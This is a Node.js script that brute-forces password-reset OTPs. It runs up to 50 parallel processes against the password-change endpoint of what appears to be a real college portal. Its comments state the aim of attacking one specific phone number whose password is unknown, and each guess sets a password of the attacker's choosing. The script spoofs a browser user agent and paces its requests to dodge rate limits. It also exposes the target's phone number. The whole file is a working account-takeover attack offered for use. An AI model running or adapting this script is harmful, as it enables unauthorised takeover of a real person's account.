const cluster = require('cluster');
const os = require('os');
const https = require('https');


const CONFIG = {

    MIN_OTP: 200000,
    MAX_OTP: 250000,







  
    NUM_PROCESSES: process.env.PROCESSES || 50,
    
  

    DIRECTION: process.env.DIRECTION || 'desc',
    
   
    
  // we are going to attack this nuber
  // right now we dont know its passowrd 
    PHONE: "91-8603357770",
    NEW_PASSWORD: "@Mycustom2r6",
    // lets start the attack 
    // now leets try with this password now 
    
   
    API_URL: 'https://jiet.digiicampus.com/api/userManagement/change/password',
    
   
    DELAY_MS: parseInt(process.env.DELAY_MS) || 50, 
    MAX_RETRIES: parseInt(process.env.MAX_RETRIES) || 3, 
    RETRY_DELAY_MS: parseInt(process.env.RETRY_DELAY_MS) || 500, 
    TIMEOUT_MS: parseInt(process.env.TIMEOUT_MS) || 10000  
};

// ========== MASTER PROCESS ==========
if (cluster.isMaster || cluster.isPrimary) {
    console.log(`\n${'='.repeat(80)}`);
    console.log(` MULTI-PROCESS OTP BRUTE FORCE`);
    console.log(`${'='.repeat(80)}`);
    console.log(` Configuration:`);
    console.log(`   ├─ Number of Processes: ${CONFIG.NUM_PROCESSES}`);
    console.log(`   ├─ Search Direction: ${CONFIG.DIRECTION.toUpperCase()} (${CONFIG.DIRECTION === 'asc' ? '100000→999999' : '999999→100000'})`);
    console.log(`   ├─ OTP Range: ${CONFIG.MIN_OTP} - ${CONFIG.MAX_OTP}`);
    console.log(`   ├─ Total OTPs to test: ${CONFIG.MAX_OTP - CONFIG.MIN_OTP + 1}`);
    console.log(`   ├─ Delay between requests: ${CONFIG.DELAY_MS}ms`);
    console.log(`   ├─ Max retries per OTP: ${CONFIG.MAX_RETRIES}`);
    console.log(`   └─ Request timeout: ${CONFIG.TIMEOUT_MS}ms`);
    console.log(`${'='.repeat(80)}\n`);

    const totalOTPs = CONFIG.MAX_OTP - CONFIG.MIN_OTP + 1;
    const otpsPerProcess = Math.ceil(totalOTPs / CONFIG.NUM_PROCESSES);
    
    let activeWorkers = 0;
    let foundOTP = false;

    // Spawn worker processes
    for (let i = 0; i < CONFIG.NUM_PROCESSES; i++) {
        const rangeStart = CONFIG.MIN_OTP + (i * otpsPerProcess);
        const rangeEnd = Math.min(rangeStart + otpsPerProcess - 1, CONFIG.MAX_OTP);
        
        // Skip if range is invalid
        if (rangeStart > CONFIG.MAX_OTP) break;
        
        const worker = cluster.fork({
            WORKER_ID: i + 1,
            RANGE_START: rangeStart,
            RANGE_END: rangeEnd,
            DIRECTION: CONFIG.DIRECTION,
            PHONE: CONFIG.PHONE,
            NEW_PASSWORD: CONFIG.NEW_PASSWORD,
            API_URL: CONFIG.API_URL,
            DELAY_MS: CONFIG.DELAY_MS,
            MAX_RETRIES: CONFIG.MAX_RETRIES,
            RETRY_DELAY_MS: CONFIG.RETRY_DELAY_MS,
            TIMEOUT_MS: CONFIG.TIMEOUT_MS
        });
        
        activeWorkers++;
        
        console.log(` Worker ${i + 1} spawned | Range: ${rangeStart} - ${rangeEnd} (${rangeEnd - rangeStart + 1} OTPs)`);
    }
    
    console.log(`\n🔄 All ${activeWorkers} workers started. Searching for valid OTP...\n`);

    // Listen for messages from workers
    cluster.on('message', (worker, message) => {
        if (message.type === 'SUCCESS') {
            if (!foundOTP) {
                foundOTP = true;
                
                console.log(`\n${'='.repeat(80)}`);
                console.log(` SUCCESS! VALID OTP FOUND! `);
                console.log(`${'='.repeat(80)}`);
                console.log(` Worker ${message.workerId} found the correct OTP!`);
                console.log(` OTP: ${message.otp}`);
                console.log(` Status Code: ${message.status}`);
                console.log(` Response: ${message.body}`);
                console.log(`${'='.repeat(80)}\n`);
                
              
                console.log(` Shutting down all workers...\n`);
                for (const id in cluster.workers) {
                    cluster.workers[id].kill();
                }
                
                // Exit the master process
                setTimeout(() => {
                    console.log(` All workers stopped. Exiting...`);
                    process.exit(0);
                }, 1000);
            }
        } else if (message.type === 'PROGRESS') {
            
            // console.log(`Worker ${message.workerId}: Tried ${message.tried} OTPs`);
        }
    });

    // Handle worker exit
    cluster.on('exit', (worker, code, signal) => {
        activeWorkers--;
        
        if (!foundOTP) {
            console.log(`  Worker ${worker.process.pid} exited (code: ${code})`);
        }
        
        // If all workers finished without finding OTP
        if (activeWorkers === 0 && !foundOTP) {
            console.log(`\n${'='.repeat(80)}`);
            console.log(` All workers completed. No valid OTP found in the range.`);
            console.log(`${'='.repeat(80)}\n`);
            process.exit(1);
        }
    });

    // Handle Ctrl+C
    process.on('SIGINT', () => {
        console.log(`\n\n Received SIGINT. Shutting down all workers...\n`);
        for (const id in cluster.workers) {
            cluster.workers[id].kill();
        }
        process.exit(0);
    });

} else {
    // ========== WORKER PROCESS ==========
    const WORKER_ID = parseInt(process.env.WORKER_ID);
    const RANGE_START = parseInt(process.env.RANGE_START);
    const RANGE_END = parseInt(process.env.RANGE_END);
    const DIRECTION = process.env.DIRECTION;
    const DELAY_MS = parseInt(process.env.DELAY_MS);
    const MAX_RETRIES = parseInt(process.env.MAX_RETRIES);
    const RETRY_DELAY_MS = parseInt(process.env.RETRY_DELAY_MS);
    const TIMEOUT_MS = parseInt(process.env.TIMEOUT_MS);
    
    // Helper function to delay
    const sleep = (ms) => new Promise(resolve => setTimeout(resolve, ms));
    
    // HTTP request function using native https module
    async function resetPassword(otp, retryCount = 0) {
        const data = JSON.stringify({
            phone: process.env.PHONE,
            otp: otp.toString(),
            newPassword: process.env.NEW_PASSWORD
        });

        return new Promise((resolve) => {
            const options = {
                hostname: 'jiet.digiicampus.com',
                port: 443,
                path: '/api/userManagement/change/password',
                method: 'PUT',
                headers: {
                    'Host': 'jiet.digiicampus.com',
                    'Content-Type': 'application/json;charset=UTF-8',
                    'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36',
                    'Origin': 'https://jiet.digiicampus.com',
                    'Referer': 'https://jiet.digiicampus.com/resetPasswordUsingOTP',
                    'Content-Length': data.length
                },
                timeout: TIMEOUT_MS
            };

            const req = https.request(options, (res) => {
                let responseData = '';

                res.on('data', (chunk) => {
                    responseData += chunk;
                });

                res.on('end', () => {
                    resolve({
                        status: res.statusCode,
                        otp: otp,
                        body: responseData,
                        retried: retryCount
                    });
                });
            });

            req.on('error', async (error) => {
                // Retry on network error
                if (retryCount < MAX_RETRIES) {
                    await sleep(RETRY_DELAY_MS);
                    const result = await resetPassword(otp, retryCount + 1);
                    resolve(result);
                } else {
                    resolve({
                        status: 0,
                        otp: otp,
                        error: error.message,
                        retried: retryCount
                    });
                }
            });

            req.on('timeout', async () => {
                req.destroy();
                // Retry on timeout
                if (retryCount < MAX_RETRIES) {
                    await sleep(RETRY_DELAY_MS);
                    const result = await resetPassword(otp, retryCount + 1);
                    resolve(result);
                } else {
                    resolve({
                        status: 0,
                        otp: otp,
                        error: 'Request timeout',
                        retried: retryCount
                    });
                }
            });

            req.write(data);
            req.end();
        });
    }

    async function startWorker() {
        console.log(`[Worker ${WORKER_ID}] 🔍 Starting search: ${RANGE_START} → ${RANGE_END} (${DIRECTION})`);
        
        let current = DIRECTION === 'asc' ? RANGE_START : RANGE_END;
        let tried = 0;
        
        while (true) {
            // Check if we've completed our range
            if (DIRECTION === 'asc' && current > RANGE_END) break;
            if (DIRECTION === 'desc' && current < RANGE_START) break;
            
            const currentOtp = current;
            
            // Move to next OTP
            if (DIRECTION === 'asc') {
                current++;
            } else {
                current--;
            }
            
            tried++;
            
            // Try the OTP (with retries)
            const result = await resetPassword(currentOtp);

            if (result.status === 200) {
                // SUCCESS - Found the correct OTP!
                process.send({
                    type: 'SUCCESS',
                    workerId: WORKER_ID,
                    otp: result.otp,
                    status: result.status,
                    body: result.body
                });
                
                console.log(`[Worker ${WORKER_ID}]  SUCCESS! Found OTP: ${result.otp}`);
                process.exit(0);
                
            } else if (result.status === 0) {
                // Network error (even after retries)
                console.log(`[Worker ${WORKER_ID}]   NETWORK ERROR for OTP: ${result.otp} (tried ${result.retried + 1} times) - ${result.error}`);
                
            } else {
                // Wrong OTP - got status 400 or other
                if (result.retried > 0) {
                    console.log(`[Worker ${WORKER_ID}] ❌ FAILED OTP: ${result.otp} | Status: ${result.status} (retried ${result.retried} times)`);
                } else {
                    console.log(`[Worker ${WORKER_ID}] ❌ FAILED OTP: ${result.otp} | Status: ${result.status}`);
                }
            }
            
            // Delay before next request to avoid rate limiting
            await sleep(DELAY_MS);
            
            // Send progress update every 50 OTPs
            if (tried % 50 === 0) {
                process.send({
                    type: 'PROGRESS',
                    workerId: WORKER_ID,
                    tried: tried
                });
            }
        }
        
        console.log(`[Worker ${WORKER_ID}]  Completed range. Tried ${tried} OTPs.`);
        process.exit(0);
    }

    // Start the worker
    startWorker().catch(error => {
        console.error(`[Worker ${WORKER_ID}] ❌ Fatal error:`, error);
        process.exit(1);
    });
}
